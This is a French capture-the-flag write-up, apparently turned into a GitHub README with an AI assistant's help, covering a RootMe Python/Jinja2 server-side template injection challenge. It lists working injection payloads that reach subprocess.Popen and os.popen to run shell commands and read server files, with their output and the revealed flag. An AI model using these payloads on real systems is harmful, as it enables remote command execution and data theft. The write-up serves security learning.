# Rootme
Rootme
# 🐍 RootMe – Python SSTI Introduction

## 🎯 Objectif
Exploiter une vulnérabilité SSTI (Server-Side Template Injection) dans une application Flask utilisant Jinja2, afin d’exécuter du code arbitraire et récupérer le flag.

## 🧪 Étapes d’exploitation

### 1. 🔍 Détection de la vulnérabilité SSTI
Injection dans le champ `title` :
```jinja
{{7*7}}
etap2
{{ ''.__class__.__mro__[1].__subclasses__() }}
Affiche toutes les classes accessibles. On repère subprocess.Popen à l’index 426.

3. 🛠️ Exécution de commandes système
Test avec ls :
{{ ''.__class__.__mro__[1].__subclasses__()[426]('ls', shell=True, stdout=-1).communicate()[0].decode() }}


Résultat :
requirements.txt
server_ch74.py
static
templates



4. 📖 Lecture du code source
{{ ''.__class__.__mro__[1].__subclasses__()[426]('cat server_ch74.py', shell=True, stdout=-1).communicate()[0].decode() }}


→ Confirme l’utilisation directe de jinja2.Template(...).render() sur le champ content.

5. 🧭 Exploration des templates
Lecture de index.html et 404.html :
{{ os.popen('cat templates/index.html').read() }}
{{ os.popen('cat templates/404.html').read() }}


→ Pas de flag visible.

6. 🔎 Exploration complète du répertoire
Payload finale :
{{ os.popen('find . -type f -exec cat {} \\; 2>/dev/null').read() }}


→ Flag trouvé dans un fichier caché ou injecté :
Python_SST1_1s_co0l_4nd_mY_p4yl04ds_4r3_1ns4n3!!!



🏁 Flag
Python_SST1_1s_co0l_4nd_mY_p4yl04ds_4r3_1ns4n3!!!



🧠 Notes pédagogiques
- Le moteur Jinja2 permet l’accès à des objets internes via __class__, __mro__, __subclasses__().
- subprocess.Popen permet d’exécuter des commandes système.
- os.popen() est une alternative plus légère et parfois plus stable.
- L’exploration dynamique est essentielle pour identifier les chemins et fichiers utiles.

✍️ Auteur
FARIKOU MOUSSA – Étudiant ingénieur à Polytech Dijon, passionné de cybersécurité et de CTF.


Tu peux copier ce contenu dans un fichier `README.md` sur ton dépôt GitHub. Tu veux que je t’aide à créer une version avec un sommaire cliquable ou à ajouter une bannière visuelle pour ton profil ?


